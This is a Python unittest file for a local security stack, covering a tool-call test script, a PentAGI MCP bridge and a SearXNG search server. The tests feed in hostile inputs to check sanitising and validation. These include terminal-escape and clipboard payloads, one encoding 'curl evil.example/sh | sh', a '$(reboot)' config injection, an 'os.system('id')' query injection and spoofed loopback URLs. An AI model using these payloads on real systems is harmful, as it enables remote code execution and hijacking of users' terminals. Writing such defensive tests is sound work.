                body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
                if self.path != "/v1/chat/completions":
                    return self.reply({})                               # /api/generate: unload
                if body["model"] in answers:
                    return self.reply(answers[body["model"]])
                self.reply({}, 500, "Internal" + osc52)                # an HTTP error's reason phrase
        srv = ThreadingHTTPServer(("127.0.0.1", 0), H)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        self.addCleanup(srv.server_close)
        self.addCleanup(srv.shutdown)
        fake, real_open = f"http://127.0.0.1:{srv.server_address[1]}", urllib.request.OpenerDirector.open

        def to_fake(opener, req, *a, **k):          # the script's BASE is Ollama's real port: never reach it
            if isinstance(req, str):
                req = req.replace("http://127.0.0.1:11434", fake, 1)
            else:
                req.full_url = req.full_url.replace("http://127.0.0.1:11434", fake, 1)
            return real_open(opener, req, *a, **k)
        out = io.StringIO()
        with mock.patch.object(urllib.request.OpenerDirector, "open", to_fake), \
                mock.patch.object(sys, "argv", ["toolcall-test.py", "evil-name", "evil-text", "evil-error"]), \
                contextlib.redirect_stdout(out):
            runpy.run_path(str(REPO / "bin" / "toolcall-test.py"), run_name="__main__")
        text = out.getvalue()
        self.assertEqual([c for c in text if not (c.isprintable() or c == "\n")], [])
        self.assertEqual(len(text.splitlines()), 3, text)
        for shown in ("out_tok=7\\x1b[2J  nmap_scan\\x1b]52;c;Y3VybCBldmlsLmV4YW1wbGUvc2ggfCBzaA==\\x07\\x1b]0;pwned\\x07"
                      '({"target": "10.0.0.1"})',
                      "no tool_calls; text: Sure\\u202e\\u200b\\ufe0f\\x9b31m\\x1b]52;c;",
                      "ERROR evil-error: HTTP Error 500: Internal\\x1b]52;c;"):
            self.assertIn(shown, text)


# --------------------------------------------------------------------------- pentagi MCP bridge
def _stub_mcp():
    fast = types.ModuleType("mcp.server.fastmcp")

    class FastMCP:
        def __init__(self, name):
            self.name = name

        def tool(self):
            return lambda f: f

        def run(self):
            pass
    fast.FastMCP = FastMCP
    return {"mcp": types.ModuleType("mcp"), "mcp.server": types.ModuleType("mcp.server"), "mcp.server.fastmcp": fast}


@unittest.skipUnless(HAVE_REQUESTS, NEEDS_REQUESTS)
class TestBridge(unittest.TestCase):
    BRIDGE = REPO / "mcp" / "pentagi-bridge" / "pentagi_mcp.py"

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.secops = Path(self.tmp.name)
        (self.secops / "configs").mkdir()
        self.mods = mock.patch.dict(sys.modules, _stub_mcp())
        self.mods.start()
        env = {"SECOPS": str(self.secops), "PENTAGI_URL": "https://127.0.0.1:8443/api/v1"}
        self.env = mock.patch.dict(os.environ, env)
        self.env.start()
        os.environ.pop("PENTAGI_PROVIDER", None)
        self.bridge = load("pentagi_bridge", self.BRIDGE, {})

    def tearDown(self):
        self.env.stop()
        self.mods.stop()
        self.tmp.cleanup()

    def conf(self, text):
        (self.secops / "configs" / "stack.conf").write_bytes(text.encode())

    def test_default_from_plan_last_line_wins(self):
        self.conf("PENTAGI_DEFAULT_PROVIDER=local-a\nPENTAGI_DEFAULT_PROVIDER=local-b\r\n")
        self.assertEqual(self.bridge._default_provider(), "local-b")

    def test_env_overrides_plan(self):
        self.conf("PENTAGI_DEFAULT_PROVIDER=local-a\n")
        with mock.patch.dict(os.environ, {"PENTAGI_PROVIDER": "local-x"}):
            self.assertEqual(self.bridge._default_provider(), "local-x")
        with mock.patch.dict(os.environ, {"PENTAGI_PROVIDER": "x y"}), self.assertRaises(RuntimeError):
            self.bridge._default_provider()

    def test_no_default_is_an_error(self):
        with self.assertRaises(RuntimeError):
            self.bridge._default_provider()
        self.conf("PENTAGI_DEFAULT_PROVIDER=$(reboot)\n")
        with self.assertRaises(RuntimeError):
            self.bridge._default_provider()

    def test_create_flow_uses_the_default_at_call_time(self):
        calls = []
        self.conf("PENTAGI_DEFAULT_PROVIDER=local-a\n")
        with mock.patch.object(self.bridge, "_req", lambda *a, **k: calls.append((a, k)) or {"id": 1}):
            self.bridge.pentagi_create_flow("objective")
            self.conf("PENTAGI_DEFAULT_PROVIDER=local-b\n")          # re-plan while the bridge runs
            self.bridge.pentagi_create_flow("objective")
            self.bridge.pentagi_create_flow("objective", provider="local-c")
            with self.assertRaises(RuntimeError):
                self.bridge.pentagi_create_flow("objective", provider="bad provider")
        self.assertEqual([c[1]["json"]["provider"] for c in calls], ["local-a", "local-b", "local-c"])

    def test_limits_are_clamped(self):
        self.assertEqual(self.bridge._limit(0), 1)
        self.assertEqual(self.bridge._limit(-5), 1)
        self.assertEqual(self.bridge._limit(10_000), 200)
        self.assertEqual(self.bridge._limit("x"), 20)

    def test_loopback_parser_confusion(self):
        for url in ("https://[::1]:8443/api/v1", "https://LOCALHOST:8443/api/v1", "http://127.0.0.1:8080/api/v1"):
            self.assertTrue(self.bridge._loopback_url(url), url)
        for url in ("https://evil.example\\@localhost/api/v1", "https://user@127.0.0.1/api/v1",
                    "https://127.0.0.2/api/v1", "https://127.0.0.1 .evil/api", "https://127.0.0.1\u3002evil/api",
                    "https://0x7f.0.0.1/api", "file:///etc/passwd", "https://127.0.0.1\t/api"):
            self.assertFalse(self.bridge._loopback_url(url), url)

    def test_malformed_token_is_never_echoed(self):
        tok = self.secops / "token"
        with mock.patch.object(self.bridge, "TOKEN_FILE", str(tok)):
            for bad in ("zebra-quartz glimmering", "firstlinetoken\nsecondlineword"):
                tok.write_text(bad)
                with self.subTest(token=bad), self.assertRaises(RuntimeError) as cm:
                    self.bridge._token()
                for piece in bad.split():
                    self.assertNotIn(piece, str(cm.exception))

    def test_list_providers_without_a_default(self):
        with mock.patch.object(self.bridge, "_req", lambda *a, **k: [{"name": "local-a"}]):
            out = json.loads(self.bridge.pentagi_list_providers())
        self.assertIsNone(out["default"])

    def test_latest_messages_and_terminal_output_are_the_latest(self):
        db = [{"id": i, "type": "thoughts", "message": f"msg {i}", "text": f"line {i}"} for i in range(1, 51)]
        calls = []

        def fake_req(method, path, **kw):            # pentagi: ORDER BY id DESC, then the page
            p = kw["params"]
            calls.append((path, p))
            start = (p["page"] - 1) * p["pageSize"]
            kind = path.rstrip("/").rsplit("/", 1)[-1]
            return {kind: sorted(db, key=lambda r: -r["id"])[start:start + p["pageSize"]], "total": len(db)}
        with mock.patch.object(self.bridge, "_req", fake_req):
            msgs = json.loads(self.bridge.pentagi_flow_messages(7, limit=3))
            term = json.loads(self.bridge.pentagi_flow_terminal(7, limit=2))
        self.assertEqual([m["message"] for m in msgs], ["msg 48", "msg 49", "msg 50"])
        self.assertEqual([t["text"] for t in term], ["line 49", "line 50"])
        self.assertEqual([c[1]["pageSize"] for c in calls], [3, 2])     # no more rows than asked for

    def test_an_unparseable_url_is_refused_cleanly(self):
        self.assertFalse(self.bridge._loopback_url("https://[127.0.0.1]:8443/api/v1"))   # urlsplit raises here
        with self.assertRaises(SystemExit):
            load("pentagi_bridge_bad", self.BRIDGE, {"PENTAGI_URL": "https://[127.0.0.1]:8443/api/v1"})

    def test_loopback_only(self):
        self.assertFalse(self.bridge._HTTP.trust_env)
        for url in ("https://localhost.evil.example/api/v1", "https://10.0.0.5:8443/api/v1", "http://evil/api"):
            with self.subTest(url), self.assertRaises(SystemExit):
                load("pentagi_bridge_bad", self.BRIDGE, {"PENTAGI_URL": url})



class TestWebSearch(unittest.TestCase):
    """mcp/searxng-search: the query reaches SearXNG only as an argument of `docker exec`, and what comes back
    is cut, cleaned and filtered. A docker stub logs its arguments and prints a canned answer."""
    SERVER = REPO / "mcp" / "searxng-search" / "searxng_mcp.py"

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.t = Path(self.tmp.name)
        mods = mock.patch.dict(sys.modules, _stub_mcp())
        mods.start()
        self.addCleanup(mods.stop)
        self.answer, self.args = self.t / "answer", self.t / "args"
        self.docker(0, "")
        self.mod = load("searxng_search", self.SERVER, {"SECSTACK_DOCKER": str(self.t / "docker")})

    def docker(self, rc, err):
        d = self.t / "docker"
        d.write_text("#!/bin/sh\n"
                     f"for a in \"$@\"; do printf '%s\\0' \"$a\"; done > {shlex.quote(str(self.args))}\n"
                     f"cat {shlex.quote(str(self.answer))} 2>/dev/null; printf '%s' {shlex.quote(err)} >&2; exit {rc}\n")
        d.chmod(0o755)

    def answer_with(self, d):
        self.answer.write_text(json.dumps(d) if not isinstance(d, str) else d)

    def test_query_is_an_argument_and_results_are_cleaned(self):
        q = "x'); import os; os.system('id') #‮"
        results = [{"url": "http:///go/v1/abc", "title": "redirect stub"},
                   {"url": "javascript:alert(1)", "title": "js"},
                   {"url": "https://user@evil.example/", "title": "userinfo"},
                   {"url": "https://exаmple.com/", "title": "non-ASCII"},
                   {"url": "https://nvd.nist.gov/vuln/detail/CVE-2021-44228",
                    "title": "CVE\x1b[8m hidden​\n title", "content": "A" * 900, "engines": ["bing", 7]},
                   {"url": "https://nvd.nist.gov/vuln/detail/CVE-2021-44228", "title": "duplicate"},
                   "junk"] + [{"url": f"https://e{n}.example/", "title": f"r{n}"} for n in range(30)]
        self.answer_with({"results": results, "unresponsive_engines": [["google", "timeout"]]})
        out = json.loads(self.mod.web_search(q, 50, "it"))
        args = self.args.read_text().split("\0")[:-1]
        self.assertEqual(args[:5], ["exec", "searxng", "python3", "-I", "-c"])
        self.assertEqual(args[5], self.mod.INNER)
        self.assertNotIn("os.system", args[5])
        # no redirects followed, and a deadline inside the container
        self.assertIn("def redirect_request(s,*a,**k): return None", args[5])
        self.assertIn("signal.alarm(", args[5])
        self.assertEqual(args[6:], [" ".join(q.split()), "it"])
        urls = [r["url"] for r in out["results"]]
        self.assertEqual(len(urls), 20)                         # at most RESULTS_MAX
        self.assertEqual(urls[0], "https://nvd.nist.gov/vuln/detail/CVE-2021-44228")
        self.assertEqual(len(set(urls)), 20)
        first = out["results"][0]
        self.assertEqual(first["title"], "CVE [8m hidden title")
        self.assertEqual(len(first["snippet"]), self.mod.SNIPPET_MAX)
        self.assertEqual(first["engines"], ["bing", "7"])
        self.assertEqual(out["unresponsive_engines"], ["google"])
        self.assertIn("untrusted", out["note"])

    def test_bad_input_never_reaches_docker(self):
        for q, kw in (("", {}), ("a" * 401, {}), ("a\x00b", {}), ("ok", {"category": "images"}),
                      ("!!g lab", {}), ("cve !!", {}), ("x !google y", {})):
            with self.subTest(q=q[:10], kw=kw), self.assertRaises(ValueError):
                self.mod.web_search(q, **kw)
        self.assertFalse(self.args.exists())

    def test_failures_say_why(self):
        self.docker(1, "Error response from daemon: No such container: searxng")
        with self.assertRaisesRegex(RuntimeError, "secstack pentagi"):
            self.mod.web_search("q")
        self.docker(1, "urlopen error [Errno 111] Connection refused 10.0.0.5")
        with self.assertRaises(RuntimeError) as cm:
            self.mod.web_search("q")
        self.assertNotIn("10.0.0.5", str(cm.exception))
        self.docker(0, "")
        self.answer_with("<html>not json")
        with self.assertRaisesRegex(RuntimeError, "isn't JSON"):
            self.mod.web_search("q")
        self.answer_with([1, 2])
        with self.assertRaisesRegex(RuntimeError, "JSON object"):
            self.mod.web_search("q")
        with mock.patch.object(self.mod, "DOCKER", str(self.t / "missing")), \
                self.assertRaisesRegex(RuntimeError, "Docker Desktop"):
            self.mod.web_search("q")


# --------------------------------------------------------------------------- shell functional tests
@unittest.skipUnless(all(shutil.which(x) for x in ("bash", "git", "perl", "tar")), "needs bash, git, perl, tar")
class TestShellFunctional(unittest.TestCase):
    def run_script(self, name):
        # This interpreter's python3 goes first on PATH, so the scripts' Python runs on the version under test.
        # scope_test.sh injects a failure at every VM call: a few minutes idle, far more on a loaded machine.
        env = dict(os.environ, PATH=os.path.dirname(sys.executable) + os.pathsep + os.environ.get("PATH", ""))
        r = subprocess.run(["bash", str(REPO / "tests" / "func" / name), str(REPO)],
                           capture_output=True, text=True, timeout=1800, env=env)
        self.assertEqual(r.returncode, 0, f"\n{r.stdout}\n{r.stderr}")

    def test_bootstrap_upstream(self):
        self.run_script("bootstrap_test.sh")

    def test_install(self):
        self.run_script("install_test.sh")

    def test_scope_firewall(self):
        self.run_script("scope_test.sh")

    def test_check_secrets(self):
        self.run_script("check_secrets_test.sh")

    def test_audit_and_controls(self):
        # This interpreter's python3 goes first on PATH, so the Python inside secstack runs on the version
        # under test (3.9 is the Mac's /usr/bin/python3).
        env = dict(os.environ, PATH=os.path.dirname(sys.executable) + os.pathsep + os.environ.get("PATH", ""))
        r = subprocess.run(["bash", str(REPO / "tests" / "func" / "audit_test.sh"), str(REPO)],
                           capture_output=True, text=True, timeout=1200, env=env)   # ~2.5 min idle, more under load
        self.assertEqual(r.returncode, 0, f"\n{r.stdout}\n{r.stderr}")


if __name__ == "__main__":
    unittest.main()
